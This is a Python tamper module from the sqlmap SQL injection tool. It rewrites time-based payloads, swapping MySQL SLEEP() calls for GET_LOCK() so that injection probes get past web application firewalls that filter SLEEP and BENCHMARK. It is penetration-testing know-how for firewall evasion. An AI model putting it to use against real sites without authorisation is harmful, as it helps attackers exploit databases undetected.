#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.data import kb
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Replaces instances like 'SLEEP(5)' with (e.g.) "GET_LOCK('ETgP',5)"

    Requirement:
        * MySQL

    Tested against:
        * MySQL 5.0 and 5.5

    Notes:
        * Useful to bypass very weak and bespoke web application firewalls
          that filter the SLEEP() and BENCHMARK() functions

        * GET_LOCK() waits only while the same lock is held by another session. Hence, there is a delay
          only if the target uses persistent (or pooled) connections and the lock was already taken by
          some of the previous requests (served through a different one)

        * Reference: https://zhuanlan.zhihu.com/p/35245598

    >>> tamper('SLEEP(5)') == "GET_LOCK('%s',5)" % kb.aliasName
    True
    """

    if payload:
        payload = re.sub(r"\bSLEEP\(", "GET_LOCK('%s'," % kb.aliasName, payload)

    return payload
